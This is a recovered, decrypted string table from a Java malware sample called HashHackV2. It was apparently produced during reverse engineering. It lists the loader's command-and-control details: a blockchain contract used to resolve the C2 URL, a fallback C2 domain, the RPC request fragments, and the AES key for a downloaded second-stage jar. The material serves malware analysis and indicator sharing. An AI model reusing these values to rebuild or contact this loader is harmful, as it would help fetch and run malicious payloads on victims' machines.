package dev.jnic.core;

/**
 * RECOVERED SOURCE - HashHackV2.jar
 *
 * String store, fully decrypted. In the shipped jar every value is stored as
 * two interleaved int[] blobs (D1/D2) and decoded at runtime through
 * Obf.load(); here the plaintext is inlined instead, which is what the
 * runtime value ends up being. The original encrypted arrays are preserved
 * in the CFR dump (HashHackV2_cfr_raw/dev/jnic/core/Strings.java).
 */
final class Strings {

    /** Ethereum mainnet contract that serves the current C2 URL + signature. */
    static final String CONTRACT_ADDRESS = "0x3a2529b6a63185d8d749f1e327f3377fd4981667";

    /** Hard-coded fallback / effective C2. */
    static final String C2_FALLBACK = "https://c2.hashhack.pl";

    /** eth_call function selector invoked on the contract. */
    static final String MAGIC = "0xe00fe2eb";

    /** JSON-RPC body fragments: PREFIX + <contract address> + SUFFIX. */
    static final String PAYLOAD_PREFIX = "{\"jsonrpc\":\"2.0\",\"method\":\"eth_call\",\"params\":[{\"to\":\"";
    static final String PAYLOAD_SUFFIX = "\",\"data\":\"0xe00fe2eb\"},\"latest\"],\"id\":1}]";
    //                                                     NOTE: trailing ']' = invalid JSON (build bug)

    /** AES-256-GCM key for the stage-2 jar downloaded from {c2}/files/jar/module. */
    static final String AES_KEY = "80a9bf02479aa32396b70156ebf7e64ed4c9df23bf1023d1fcacec26623300ac";

    private Strings() {
    }
}
